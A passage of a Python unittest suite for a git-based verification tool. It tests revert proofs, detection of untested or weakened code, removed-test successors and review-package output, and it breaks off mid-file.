        base = self.run_git("rev-parse", "HEAD")
        (self.tmp / "t*").write_text("note\n", encoding="utf-8")
        (self.tmp / "tests" / "test_c.py").write_text("raise SystemExit(0)\n", encoding="utf-8")
        self.run_git("add", "-A")
        self.run_git("commit", "-qm", "note and test c")
        r = t.revert_proof(base, "HEAD", self.cmd("c"), repo=str(self.tmp), fix_commits=["HEAD"])
        self.assertFalse(r["proved"], r["line"])  # the test passes with only the note reverted: it doesn't bite
        r = t.revert_proof(base, "HEAD", self.cmd("c"), repo=str(self.tmp))
        self.assertFalse(r["proved"], r["line"])

    def test_the_users_git_config_doesnt_change_the_patch(self):
        for key, value in (("diff.noprefix", "true"), ("color.diff", "always"), ("color.ui", "always"),
                           ("diff.external", "false"), ("diff.mnemonicPrefix", "true")):
            with self.subTest(key=key):
                self.run_git("config", key, value)
                try:
                    r = t.revert_proof(self.base, self.head, self.cmd("a"), repo=str(self.tmp),
                                       fix_commits=[self.fix_a])
                    self.assertTrue(r["proved"], r)
                finally:
                    self.run_git("config", "--unset", key)

    def test_the_same_commit_twice_and_a_one_line_proof(self):
        r = t.revert_proof(self.base, self.head, self.cmd("a"), repo=str(self.tmp),
                           fix_commits=[self.fix_a, self.fix_a[:10], "HEAD~3"])
        self.assertTrue(r["proved"], r)
        self.assertEqual(r["fix_commits"], [self.fix_a])
        self.assertNotIn("\n", r["line"])

    def test_bad_proof_fields_are_refused_up_front(self):
        good = {"base": self.base, "head": self.head, "test_command": self.cmd("a"), "fix_commits": [self.fix_a]}
        for field, value in (("timeout", "600"), ("timeout", None), ("timeout", True), ("timeout", 0),
                             ("test_command", 5), ("fix_commits", "HEAD"), ("fix_commits", [1]), ("base", 7)):
            with self.subTest(field=field, value=value):
                with self.assertRaises(t.ToolError):
                    t.revert_proofs([good, dict(good, **{field: value})], repo=str(self.tmp))

    def test_an_unexpected_error_is_that_proofs_alone(self):
        good = {"base": self.base, "head": self.head, "test_command": self.cmd("a"), "fix_commits": [self.fix_a]}
        real = t.revert_proof

        def flaky(base, head, test_command, **kw):
            if test_command == "boom":
                raise RuntimeError("boom")
            return real(base, head, test_command, **kw)
        with mock.patch.object(t, "revert_proof", flaky):
            r = t.revert_proofs([dict(good, test_command="boom"), good], repo=str(self.tmp))
        self.assertIn("RuntimeError", r["results"][0]["error"])
        self.assertTrue(r["results"][1]["proved"])

    def test_a_large_long_check_parallel_is_capped(self):
        with mock.patch.dict(os.environ, {"PROOFMARK_LONG_CHECK_PARALLEL": "64"}):
            r = t.revert_proofs([{"base": self.base, "head": self.head, "test_command": self.cmd("a"),
                                  "fix_commits": [self.fix_a]}], repo=str(self.tmp))
        self.assertEqual(r["parallel"], t.MAX_PROOFS)

    def test_a_refusal_names_the_head_to_prove_at(self):
        # Third black-box round (m1): "name the later commit too" led into the separate-fixes refusal when a tests-only
        # commit lay between, and "prove at an earlier head" named no head.
        (self.tmp / "src" / "a.py").write_text("def f():\n    return 1  # refix\n", encoding="utf-8",
                                                newline="\n")
        self.run_git("commit", "-qam", "refix a same line")
        with self.assertRaises(t.ToolError) as cm:
            t.revert_proof(self.base, "HEAD", self.cmd("a"), repo=str(self.tmp), fix_commits=[self.fix_a])
        msg = str(cm.exception)
        self.assertIn(f"head {self.head[:12]}", msg)  # the commit before the first later change to its files
        self.assertNotIn("in fix_commits too", msg)  # test b's tests-only commit lies between: naming it can't work
        self.assertTrue(t.revert_proof(self.base, self.head, self.cmd("a"), repo=str(self.tmp),
                                       fix_commits=[self.fix_a])["proved"])

    def test_every_range_tool_refuses_a_reversed_range_alike(self):
        # m3, m4: check_weakened, self_check and review_package refuse it with the others' sentence.
        want = f"{self.base} isn't built on {self.head} (wrong branch, a reversed range, or rebase it first)"
        for tool in (t.check_weakened, t.self_check, t.review_package):
            with self.subTest(tool=tool.__name__):
                with self.assertRaises(t.ToolError) as cm:
                    tool(self.head, self.base, repo=str(self.tmp))
                self.assertEqual(str(cm.exception), want)

    def test_a_command_missing_its_module_on_both_sides_says_so(self):
        # Suggestion box #68: `python -m pytest` with no pytest installed failed the same way red and green.
        (self.tmp / ".proofmark.toml").write_text('[tests]\nrun_one = "python3 {files}"\n', encoding="utf-8")
        self.run_git("add", "-A")
        self.run_git("commit", "-qm", "settings")
        rc.trust(str(self.tmp))
        py = Path(sys.executable).as_posix()
        r = t.revert_proof(self.base, "HEAD", f'"{py}" -m no_such_runner_mod tests/test_a.py', repo=str(self.tmp),
                           fix_commits=[self.fix_a])
        self.assertFalse(r["proved"])
        text = " ".join(r["problems"])
        self.assertIn("no_such_runner_mod", text)
        self.assertIn("python3 tests/test_a.py", text)  # tests.run_one filled with the test files kept
        # When that is the very command that failed, it says the interpreter lacks the module instead.
        (self.tmp / ".proofmark.toml").write_text('[tests]\nrun_one = "python3 -m no_such_runner_mod {files}"\n',
                                                  encoding="utf-8")
        self.run_git("commit", "-qam", "settings 2")
        rc.trust(str(self.tmp))
        r = t.revert_proof(self.base, "HEAD", "python3 -m no_such_runner_mod tests/test_a.py tests/test_b.py",
                           repo=str(self.tmp), fix_commits=[self.fix_a])
        self.assertIn("PROOFMARK_TEST_PYTHON", " ".join(r["problems"]))

    def test_several_proofs_run_in_parallel(self):
        proofs = [{"base": self.base, "head": self.head, "test_command": self.cmd("a"), "fix_commits": [self.fix_a]},
                  {"base": self.base, "head": self.head, "test_command": self.cmd("b"), "fix_commits": [self.fix_b]},
                  {"base": self.base, "head": self.head, "test_command": self.cmd("b"), "fix_commits": [self.fix_a]}]
        r = t.revert_proofs(proofs, repo=str(self.tmp), parallel=3)
        self.assertEqual([x["proved"] for x in r["results"]], [True, True, False])  # b's test doesn't need a's fix
        self.assertFalse(r["proved_all"])
        self.assertEqual(r["parallel"], 3)
        self.assertEqual(len(r["lines"]), 3)
        self.assertTrue(r["lines"][2].startswith("REVERT PROOF: not shown"))
        self.assertEqual(self.run_git("worktree", "list").count("\n"), 0)
        bad = t.revert_proofs([{"base": self.base, "head": self.head, "test_command": ""}] + proofs[:1],
                              repo=str(self.tmp))
        self.assertIn("test_command is empty", bad["results"][0]["error"])  # one bad proof doesn't stop the rest
        self.assertTrue(bad["results"][1]["proved"])
        for wrong in ([], [{"head": self.head}], [{"base": self.base, "head": self.head, "test_command": "x",
                                                 "extra": 1}]):
            with self.assertRaises(t.ToolError):
                t.revert_proofs(wrong, repo=str(self.tmp))
        with self.assertRaises(t.ToolError):
            t.revert_proofs(proofs, repo=str(self.tmp), parallel=0)

    def test_parallel_defaults_to_the_machines_long_check_setting(self):
        with mock.patch.dict(os.environ, {"PROOFMARK_LONG_CHECK_PARALLEL": "2"}):
            r = t.revert_proofs([{"base": self.base, "head": self.head, "test_command": self.cmd("a"),
                                  "fix_commits": [self.fix_a]}], repo=str(self.tmp))
        self.assertEqual(r["parallel"], 2)


class Verify(unittest.TestCase):
    """verify: the gates at "verification before completion" in one call, with a one-line summary."""

    def fixture(self, scenario):
        f = t.fixture_repo(scenario)
        self.addCleanup(shutil.rmtree, f["path"], True)
        return f

    def test_a_proved_fix_passes(self):
        f = self.fixture("fix")
        r = t.verify(f["base"], f["head"], kind="fix", test_command=f["test_command"], repo=f["path"])
        self.assertEqual(r["verdict"], "pass", r)
        self.assertTrue(r["summary"].startswith("PASS"), r["summary"])
        self.assertIn("REVERT PROOF", r["steps"]["proof"]["line"])
        self.assertEqual(r["steps"]["weakened"]["status"], "pass")
        self.assertEqual(r["steps"]["tests"]["status"], "pass")

    def test_an_unproved_fix_fails_at_the_proof(self):
        f = self.fixture("unproved")
        r = t.verify(f["base"], f["head"], kind="fix", test_command=f["test_command"], repo=f["path"])
        self.assertEqual((r["verdict"], r["steps"]["proof"]["status"]), ("fail", "fail"), r)
        self.assertIn("proof", r["summary"])

    def test_a_weakened_change_fails_at_check_weakened(self):
        f = self.fixture("weakened")
        r = t.verify(f["base"], f["head"], kind="other", test_command=f["test_command"], repo=f["path"])
        self.assertEqual((r["verdict"], r["steps"]["weakened"]["status"]), ("fail", "fail"), r)
        self.assertTrue(r["steps"]["weakened"]["hits"])

    def test_a_feature_without_a_test_first_fails(self):
        f = self.fixture("fix")
        r = t.verify(f["base"], f["head"], kind="feature", test_command=f["test_command"], repo=f["path"])
        self.assertEqual(r["steps"]["proof"]["status"], "fail", r)
        self.assertTrue(r["steps"]["proof"]["problems"])

    def test_without_a_command_the_tests_are_not_run_and_say_why(self):
        f = self.fixture("fix")
        store = os.path.join(tempfile.mkdtemp(prefix="verify-trust-"), "trusted.json")
        self.addCleanup(shutil.rmtree, os.path.dirname(store), True)
        with mock.patch.dict(os.environ, {rc.TRUST_FILE_ENV: store}):  # an empty store: the file is untrusted
            r = t.verify(f["base"], f["head"], kind="fix", repo=f["path"])
        self.assertEqual(r["verdict"], "incomplete", r)
        self.assertEqual(r["steps"]["tests"]["status"], "not run")
        self.assertTrue(r["steps"]["tests"]["reason"])
        self.assertEqual(r["steps"]["proof"]["status"], "not run")

    def test_a_docs_only_change_needs_no_tests(self):
        f = self.fixture("clean")
        r = t.verify(f["base"], f["head"], kind="other", test_command=f["test_command"], repo=f["path"])
        self.assertEqual(r["steps"]["weakened"]["status"], "pass", r)
        self.assertNotEqual(r["verdict"], "fail", r)

    def test_the_summary_never_cuts_a_command_short(self):
        # MCP test rerun n6: the summary cut the trust command mid-path ("--repo /t"), a wrong command to run.
        f = self.fixture("fix")
        store = os.path.join(tempfile.mkdtemp(prefix="verify-trust-"), "trusted.json")
        self.addCleanup(shutil.rmtree, os.path.dirname(store), True)
        with mock.patch.dict(os.environ, {rc.TRUST_FILE_ENV: store}):
            r = t.verify(f["base"], f["head"], kind="fix", repo=f["path"])
            cmd = rc.load(f["path"]).trust_command
        self.assertIn(cmd, r["steps"]["tests"]["reason"])
        s = r["summary"]
        self.assertTrue(cmd in s or "steps.tests" in s, s)
        for i in range(12, len(cmd)):
            if cmd[:i] in s:
                self.assertIn(cmd, s, f"the summary has {cmd[:i]!r} but not the whole command")

    def test_bad_kind(self):
        f = self.fixture("fix")
        with self.assertRaises(t.ToolError):
            t.verify(f["base"], f["head"], kind="bugfix", repo=f["path"])


class VerifyUntestedCode(unittest.TestCase):
    """verify: code no test covers is incomplete where the project says what its code is (code.paths)."""

    CODE = '[code]\npaths = ["src/"]\n'

    def change(self, files, toml=CODE, trusted=True, passes=True, before=None, tests=None):
        """A repository whose head commit changes `files`; src/app.py has a test, which passes at head or not. `before`
        is in the base commit too, and `tests` gets a commit of its own between the two."""
        tmp = Path(tempfile.mkdtemp(prefix="untested-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        git = git_repo(tmp)
        py = Path(sys.executable).as_posix()

        def commit(msg, contents):
            for rel, text in contents.items():
                (tmp / rel).parent.mkdir(parents=True, exist_ok=True)
                (tmp / rel).write_text(text, encoding="utf-8", newline="\n")
            git("add", "-A")
            git("commit", "-q", "-m", msg)
            return git("rev-parse", "HEAD")

        base = commit("base", {".proofmark.toml": f"{toml}[tests]\nrun_one = '\"{py}\" {{files}}'\n",
                               "src/app.py": "X = 0\n", "tests/test_app.py": f"assert {passes}\n", **(before or {})})
        if trusted:
            rc.trust(str(tmp))
        if tests:
            commit("tests", tests)
        return {"base": base, "head": commit("change", files), "repo": str(tmp)}

    def receipt(self, args):
        return t.receipt_path(Path(args["repo"]), args["head"]).exists()

    def test_verify_code_without_a_test_is_incomplete(self):
        a = self.change({"src/lib.rs": "pub fn f() {}\n"})
        r = t.verify(**a, kind="other")
        self.assertEqual(r["verdict"], "incomplete", r)
        self.assertEqual(r["steps"]["tests"]["untested"], ["src/lib.rs"])
        self.assertIn("no test covers src/lib.rs: map one in tests.map, or pass test_command", r["summary"])
        self.assertFalse(self.receipt(a))

    def test_verify_one_mapped_one_unmapped_code_path_is_incomplete(self):
        a = self.change({"src/app.py": "X = 1\n", "src/lib.rs": "pub fn f() {}\n", "notes.txt": "n\n"})
        r = t.verify(**a, kind="other")
        tests = r["steps"]["tests"]
        self.assertEqual((r["verdict"], tests["status"]), ("incomplete", "incomplete"), r)
        self.assertEqual((tests["files"], len(tests["commands"])), (["tests/test_app.py"], 1))  # it ran, and passed
        self.assertNotIn("failures", tests)
        self.assertEqual(tests["untested"], ["src/lib.rs"])  # notes.txt is unmapped too, but not code
        self.assertFalse(self.receipt(a))

    def test_verify_a_failing_test_beside_unmapped_code_still_fails(self):
        a = self.change({"src/app.py": "X = 1\n", "src/lib.rs": "pub fn f() {}\n"}, passes=False)
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["steps"]["tests"]["status"]), ("fail", "fail"), r)
        self.assertEqual(r["steps"]["tests"]["untested"], ["src/lib.rs"])

    def test_verify_test_command_covers_unmapped_code(self):
        a = self.change({"src/lib.rs": "pub fn f() {}\n"})
        r = t.verify(**a, kind="other", test_command="exit 0")
        self.assertEqual((r["verdict"], r["unmapped"]), ("pass", ["src/lib.rs"]), r)
        self.assertNotIn("untested", r["steps"]["tests"])
        self.assertTrue(self.receipt(a))
        blank = t.verify(**a, kind="other", test_command="  ")  # no command at all
        self.assertEqual(blank["verdict"], "incomplete", blank)

    def test_verify_unmapped_docs_still_pass(self):
        a = self.change({"docs/usage.md": "u\n"})
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["unmapped"]), ("pass", ["docs/usage.md"]), r)
        self.assertIn("nothing tested", r["summary"])
        self.assertTrue(self.receipt(a))

    def test_verify_without_code_paths_is_as_before(self):
        a = self.change({"src/lib.rs": "pub fn f() {}\n"}, toml="")
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["unmapped"]), ("pass", ["src/lib.rs"]), r)
        self.assertNotIn("untested", r["steps"]["tests"])
        self.assertTrue(self.receipt(a))

    def test_verify_code_the_long_check_covers_is_as_before(self):
        a = self.change({"src/lib.rs": "pub fn f() {}\n"},
                        toml=self.CODE + "[long_check]\ncommand = 'slow'\npaths = '^src/'\n")
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["unmapped"]), ("pass", []), r)
        self.assertIn("long_check", r)

    def test_verify_untrusted_settings_still_say_so_beside_untested_code(self):
        # Its own content: the trust store keys on it.
        a = self.change({"src/app.py": "X = 1\n", "src/lib.rs": "pub fn f() {}\n"},
                        toml="# never trusted\n" + self.CODE, trusted=False)
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["steps"]["tests"]["status"]), ("incomplete", "not run"), r)
        self.assertEqual(r["steps"]["tests"]["untested"], ["src/lib.rs"])
        self.assertIn("isn't trusted", r["summary"])
        self.assertIn("no test covers src/lib.rs", r["summary"])

    def test_verify_untested_code_is_incomplete_for_a_proved_fix_or_feature_too(self):
        a = self.change({"src/app.py": "X = 1\n", "src/lib.rs": "pub fn f() {}\n"},
                        tests={"tests/test_app.py": "assert open('src/app.py').read() == 'X = 1\\n'\n"})
        for kind in ("fix", "feature"):
            with self.subTest(kind=kind):
                r = t.verify(**a, kind=kind)
                self.assertEqual(r["steps"]["proof"]["status"], "pass", r)
                self.assertEqual((r["verdict"], r["steps"]["tests"]["untested"]), ("incomplete", ["src/lib.rs"]), r)
                self.assertFalse(self.receipt(a))

    CRATES = '[code]\npaths = ["crates/", "main.rs"]\n'
    LIB_A, LIB_B = "crates/a/src/lib.rs", "crates/b/src/lib.rs"

    def test_a_name_several_files_share_runs_the_test_but_covers_nothing(self):
        # Two crates' lib.rs and an unrelated test with "see lib.rs" in a comment gave a pass and a receipt.
        a = self.change({self.LIB_A: "pub fn f() {}\n"}, toml=self.CRATES,
                        before={self.LIB_B: "pub fn g() {}\n", "tests/test_see.py": "# see lib.rs\n"})
        sel = t.select_tests(**a)
        self.assertEqual((sel["tests"], sel["unmapped"]), (["tests/test_see.py"], [self.LIB_A]))
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["steps"]["tests"].get("untested")), ("incomplete", [self.LIB_A]), r)
        self.assertEqual(r["steps"]["tests"]["files"], ["tests/test_see.py"])
        self.assertFalse(self.receipt(a))

    def test_a_shared_name_at_the_root_is_still_only_a_name(self):
        a = self.change({"main.rs": "fn main() {}\n"}, toml=self.CRATES,
                        before={"crates/a/main.rs": "fn main() {}\n", "tests/test_see.py": "# see main.rs\n"})
        sel = t.select_tests(**a)
        self.assertEqual((sel["tests"], sel["unmapped"]), (["tests/test_see.py"], ["main.rs"]))

    def test_a_name_only_one_file_has_covers_it(self):
        a = self.change({self.LIB_A: "pub fn f() {}\n"}, toml=self.CRATES,
                        before={"tests/test_see.py": "# see lib.rs\n"})
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["unmapped"]), ("pass", []), r)
        self.assertTrue(self.receipt(a))

    def test_a_path_covers_a_file_whose_name_is_shared(self):
        a = self.change({self.LIB_A: "pub fn f() {}\n"}, toml=self.CRATES,
                        before={self.LIB_B: "pub fn g() {}\n", "tests/test_see.py": f"# see {self.LIB_A}\n"})
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["unmapped"]), ("pass", []), r)

    def test_a_map_covers_a_file_whose_name_is_shared(self):
        a = self.change({"src/x/app.py": "X = 1\n"}, before={"tests/test_see.py": "# see app.py\n"})
        sel = t.select_tests(**a)
        self.assertEqual((sel["tests"], sel["unmapped"]), (["tests/test_app.py", "tests/test_see.py"], []))

    def test_a_dot_in_code_paths_is_the_whole_repository(self):
        for dot in (".", "./"):
            with self.subTest(dot=dot):
                a = self.change({"src/lib.rs": "pub fn f() {}\n", "main.rs": "fn main() {}\n"},
                                toml=f'[code]\npaths = ["{dot}"]\n')
                r = t.verify(**a, kind="other")
                self.assertEqual((r["verdict"], r["steps"]["tests"].get("untested")),
                                 ("incomplete", ["main.rs", "src/lib.rs"]), r)
                self.assertFalse(self.receipt(a))

    def test_a_dot_in_code_paths_leaves_tests_and_docs_what_they_are(self):
        cfg = t.rc.load(Path(self.change({"src/lib.rs": "pub fn f() {}\n"}, toml='[code]\npaths = ["."]\n')["repo"]))
        self.assertEqual({p: t._is_code(cfg, p) for p in ("src/lib.rs", "tests/test_app.py", "docs/usage.md")},
                         {"src/lib.rs": True, "tests/test_app.py": False, "docs/usage.md": False})

    def test_tests_and_docs_inside_code_paths_are_not_untested_code(self):
        a = self.change({"tests/helper.py": "H = 1\n", "docs/usage.md": "u\n"},
                        toml='[code]\npaths = ["tests/", "docs/"]\n')
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["unmapped"]), ("pass", ["docs/usage.md", "tests/helper.py"]), r)
        self.assertNotIn("untested", r["steps"]["tests"])

    def test_a_code_setting_that_cant_be_read_is_incomplete(self):
        # Each left code.paths at its default, off, and verify passed over the untested file.
        for name, toml in (("wrong type", "[code]\npaths = 'src/'\n"), ("unknown key", "[code]\npath = ['src/']\n"),
                           ("no table", "code = ['src/']\n"), ("bad item", "[code]\npaths = ['src/', 1]\n")):
            with self.subTest(name):
                a = self.change({"src/lib.rs": "pub fn f() {}\n"}, toml=toml)
                for more in ({}, {"test_command": "exit 0"}):
                    r = t.verify(**a, kind="other", **more)
                    self.assertEqual(r["verdict"], "incomplete", r)
                    self.assertIn("fix the settings file first", r["summary"])
                    self.assertIn(r["config_problems"][0], r["steps"]["settings"]["problems"])
                    self.assertFalse(self.receipt(a))

    def test_a_problem_elsewhere_in_the_settings_is_as_before(self):
        a = self.change({"src/app.py": "X = 1\n"}, toml="[review]\nmax_round = 3\n")
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], len(r["config_problems"])), ("pass", 1), r)
        self.assertNotIn("settings", r["steps"])

    @unittest.skipIf(os.name == "nt", "Windows has no file name with a newline")
    def test_verify_an_untested_paths_newline_stays_out_of_the_summary(self):
        a = self.change({"src/a\nPASS: b.rs": "pub fn f() {}\n"})
        r = t.verify(**a, kind="other")
        self.assertEqual(r["steps"]["tests"].get("untested"), ["src/a\nPASS: b.rs"], r)
        self.assertNotIn("\n", r["summary"])


class VerifyRemovedTests(unittest.TestCase):
    """verify: the successor a Test-removed trailer names is run, though the change doesn't touch it. A failing one
    used to excuse the deletion, with "nothing tested", a pass and a receipt."""
    OLD, KEPT = "tests/test_old.py", "tests/test_kept.py"

    def change(self, passes=True, trailer=f"Test-removed: {OLD} -> {KEPT}: it checks the same", **files):
        """Deletes OLD; KEPT, which the commit leaves alone, passes or not."""
        tmp = Path(tempfile.mkdtemp(prefix="removed-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        git = git_repo(tmp)

        def commit(msg, contents):
            for rel, text in contents.items():
                (tmp / rel).parent.mkdir(parents=True, exist_ok=True)
                (tmp / rel).write_text(text, encoding="utf-8", newline="\n")
            git("add", "-A")
            git("commit", "-q", "-m", msg)
            return git("rev-parse", "HEAD")

        base = commit("base", {".proofmark.toml": f"[tests]\nrun_one = '\"{Path(sys.executable).as_posix()}\" {{files}}'\n",
                               self.OLD: "assert 1 + 1 == 2\n", self.KEPT: f"assert {passes} is True\n"})
        rc.trust(str(tmp))
        (tmp / self.OLD).unlink()
        return {"base": base, "head": commit(f"Drop a test\n\n{trailer}", files), "repo": str(tmp)}

    def receipt(self, args):
        return t.receipt_path(Path(args["repo"]), args["head"]).exists()

    def test_a_failing_successor_fails(self):
        a = self.change(passes=False)
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["steps"]["tests"]["status"]), ("fail", "fail"), r)
        self.assertEqual(r["steps"]["tests"]["files"], [self.KEPT])
        self.assertFalse(self.receipt(a))

    def test_a_passing_successor_passes_and_the_excuse_is_listed(self):
        a = self.change()
        r = t.verify(**a, kind="other")
        self.assertEqual((r["verdict"], r["steps"]["tests"]["files"]), ("pass", [self.KEPT]), r)
        self.assertEqual(r["steps"]["weakened"]["removed_tests"],
                         [f"{self.OLD}   (weakened: replaced by {self.KEPT}: it checks the same)"])
        self.assertNotIn("nothing tested", r["summary"])
        self.assertTrue(self.receipt(a))

    def test_a_test_command_must_run_the_successors_itself(self):
        a = self.change(passes=False)
        r = t.verify(**a, kind="other", test_command="exit 0")
        self.assertEqual(r["verdict"], "pass", r)
        self.assertIn(f"removed tests name {self.KEPT} as their successor: test_command must run it", r["summary"])
        self.assertEqual(len(r["steps"]["weakened"]["removed_tests"]), 1)
        self.assertNotIn("test_command must run", t.verify(**a, kind="other")["summary"])

    def test_the_successor_covers_no_changed_file(self):
        a = self.change(**{"src/lib.rs": "pub fn f() {}\n"})
        sel = t.select_tests(**a)
        self.assertEqual((sel["tests"], sel["successors"]), ([self.KEPT], [self.KEPT]))
        self.assertEqual(sel["unmapped"], ["src/lib.rs"])

    def test_only_a_test_at_head_is_selected(self):
        for name, new, want in (("missing", "tests/test_gone.py", []), ("no test", "src/a.py", []),
                                ("a glob", "tests/test_*.py", []), ("no reason", self.KEPT, [self.KEPT])):
            with self.subTest(name):
                why = "" if name == "no reason" else " why"
                sel = t.select_tests(**self.change(trailer=f"Test-removed: {self.OLD} -> {new}:{why}",
                                                   **{"src/a.py": "A = 1\n"}))
                self.assertEqual(sel["tests"], want, sel)


class RoundB2(unittest.TestCase):
    """The MCP test round's findings on review_package, select_tests, with_test_python and `repo` (b2-b4, b9, b10,
    b14, u2, w2, w3)."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="round-b2-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.git = git_repo(self.tmp)

    def commit(self, msg, **files):
        for rel, text in files.items():
            p = self.tmp / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text, encoding="utf-8", newline="\n")
        self.git("add", "-A")
        self.git("commit", "-q", "-m", msg)
        return self.git("rev-parse", "HEAD")

    def review(self, *a, **kw):
        r = t.review_package(*a, repo=str(self.tmp), **kw)
        self.addCleanup(lambda: os.path.exists(r["path"]) and os.remove(r["path"]))
        return r

    @unittest.skipIf(os.name == "nt", 'Windows forbids " in a file name')
    def test_a_path_with_a_space_keeps_its_name(self):
        # MCP test round b3/w2: git ends a ---/+++ name holding a space with a TAB, which stayed in the name.
        toml = ("[tests]\nline_rules = [{paths = '^src/', lines = 'assert', tests = [\"tests/test_x.py\"], "
                "why = \"an assert\"}]\n[review]\nguard_pattern = '^\\s*assert'\n")
        base = self.commit("base", **{".proofmark.toml": toml, "src/sp ace.py": "x = 1\n",
                                      "src/q\"uote.py": "x = 1\n", "tests/test_x.py": "pass\n",
                                      "src/sql.py": "-- keep\nx = 1\n"})
        rc.trust(str(self.tmp))
        added = self.commit("add a guard", **{"src/sp ace.py": "x = 1\nassert x > 1\n",
                                              "src/q\"uote.py": "x = 1\nassert x > 2\n"})
        sel = t.select_tests(base, added, repo=str(self.tmp))
        self.assertEqual(sel["tests"], ["tests/test_x.py"], sel)
        self.assertIn("src/sp ace.py", sel["changed"])
        self.assertIn('src/q"uote.py', sel["changed"])
        self.assertIn("src/sp ace.py", t._added_lines(self.tmp, base, added))
        removed = self.commit("drop it", **{"src/sp ace.py": "x = 1\n", "src/q\"uote.py": "x = 1\n",
                                            "src/sql.py": "x = 1\n"})
        r = self.review(added, removed)
        by_path = {g["path"]: g for g in r["deleted_guards"]}
        self.assertEqual(set(by_path), {"src/sp ace.py", 'src/q"uote.py'}, r["deleted_guards"])
        for p in by_path.values():
            self.assertEqual([x.split(" ", 1)[1] for x in p["added_by"]], ["add a guard"], p)
        # A removed line that starts with "-- " is a line, not a file header.
        self.assertEqual(t._removed_lines(self.tmp, added, removed)["src/sql.py"], ["-- keep"])

    def test_review_package_twice_at_once(self):
        # MCP test round b2: five calls on one `out` gave a file with the sections five times.
        base = self.commit("base", **{"src/a.py": "def f():\n    assert True\n"})
        head = self.commit("change", **{"src/a.py": "def f():\n    return 1\n"})
        out = self.tmp.parent / f"review-{self.tmp.name}.md"
        self.addCleanup(lambda: out.exists() and out.unlink())
        one = t.review_package(base, head, out=str(out), repo=str(self.tmp))
        want = out.read_bytes()
        with ThreadPoolExecutor(max_workers=5) as pool:
            got = list(pool.map(lambda _: t.review_package(base, head, out=str(out), repo=str(self.tmp)), range(5)))
        self.assertEqual({g["lines"] for g in got}, {one["lines"]})
        self.assertEqual(out.read_bytes(), want)
        self.assertEqual(want.count(b"## Risks"), 1)
        self.assertEqual([p.name for p in out.parent.glob(f"review-*{self.tmp.name}*") if p != out], [])

    def _review_with_replace(self, replace):
        base = self.commit("base", **{"src/a.py": "x = 1\n"})
        head = self.commit("change", **{"src/a.py": "x = 2\n"})
        out = self.tmp.parent / f"review-{self.tmp.name}.md"
        self.addCleanup(lambda: out.exists() and out.unlink())
        with mock.patch.object(t.os, "replace", side_effect=replace), mock.patch.object(t.time, "sleep"):
            try:
                return out, t.review_package(base, head, out=str(out), repo=str(self.tmp))
            except t.ToolError as e:
                return out, e

    def test_review_package_retries_a_denied_replace(self):
        real, calls = os.replace, []

        def flaky(a, b):
            calls.append(a)
            if len(calls) <= 2:
                raise PermissionError(13, "Access is denied")
            return real(a, b)
        out, r = self._review_with_replace(flaky)
        self.assertIsInstance(r, dict, r)
        self.assertEqual(len(calls), 3)
        self.assertTrue(out.exists())
        self.assertEqual([p.name for p in out.parent.glob(f"review-*{self.tmp.name}*") if p != out], [])

    def test_review_package_gives_up_on_a_replace_always_denied(self):
        def denied(a, b):
            raise PermissionError(13, "Access is denied")
        out, e = self._review_with_replace(denied)
        self.assertIsInstance(e, t.ToolError)
        self.assertIn(out.name, str(e))
        self.assertFalse(out.exists())
        self.assertEqual([p.name for p in out.parent.glob(f"review-*{self.tmp.name}*")], [])

    def test_a_guard_line_with_backticks_stays_intact(self):
        # MCP test round b14: `assert x != "`"` broke the inline code.
        line = 'assert x != "`", "no ``backticks``"'
        base = self.commit("base", **{"src/a.py": f"{line}\nassert y\n"})
        head = self.commit("drop", **{"src/a.py": "pass\n"})
        r = self.review(base, head)
        text = Path(r["path"]).read_text(encoding="utf-8").split("## Diff")[0]
        self.assertIn(f"- src/a.py: ``` {line} ```", text)
        self.assertIn("- src/a.py: `assert y`", text)

    def test_read_in_parts_is_a_whole_sentence(self):
        # MCP test round u2: the sentence stopped at "and tell a reviewer to".
        base = self.commit("base", **{"src/a.py": "x = 0\n"})
        head = self.commit("change", **{"src/a.py": "x = 1\n"})
        with mock.patch.object(t, "READ_IN_PARTS", 10):
            r = self.review(base, head)
        self.assertEqual(r["read_in_parts"], f"the file is {r['lines']} lines, more than one read takes: read it in "
                                             "parts of 10 lines (offset and limit) to the end, and tell a reviewer "
                                             "to do the same")

    def test_an_out_in_a_missing_folder_names_the_folder(self):
        # MCP test round b9: the error was sh's, with the script's path and line number.
        base = self.commit("base", **{"src/a.py": "x = 0\n"})
        head = self.commit("change", **{"src/a.py": "x = 1\n"})
        missing = self.tmp.parent / f"{self.tmp.name}-missing"
        with self.assertRaises(t.ToolError) as e:
            t.review_package(base, head, out=str(missing / "review-z.md"), repo=str(self.tmp))
        self.assertIn(str(missing), str(e.exception))
        self.assertIn("doesn't exist", str(e.exception))
        self.assertNotIn("scripts", str(e.exception))

    def test_an_empty_repo_is_refused(self):
        # MCP test round b4: repo="" used $PROOFMARK_REPO, a real project, without a word.
        base = self.commit("base", **{"src/a.py": "x = 0\n"})
        from proofmark_mcp import github as g
        from proofmark_mcp import models as m
        with mock.patch.dict(os.environ, {"PROOFMARK_REPO": str(self.tmp)}):
            self.assertEqual(t.resolve_repo(None), self.tmp.resolve())
            calls = (lambda: t.resolve_repo(""), lambda: t.project_config(""),
                     lambda: t.select_tests(base, base, repo=""), lambda: t.metrics_report(repo=""),
                     lambda: g.ci_status(repo=""), lambda: m.models(repo=""), lambda: t.resolve_repo("  "))
            for i, call in enumerate(calls):
                with self.subTest(call=i):
                    with self.assertRaisesRegex(t.ToolError, "repo is empty"):
                        call()

    def test_with_test_python_rewrites_only_the_command_word(self):
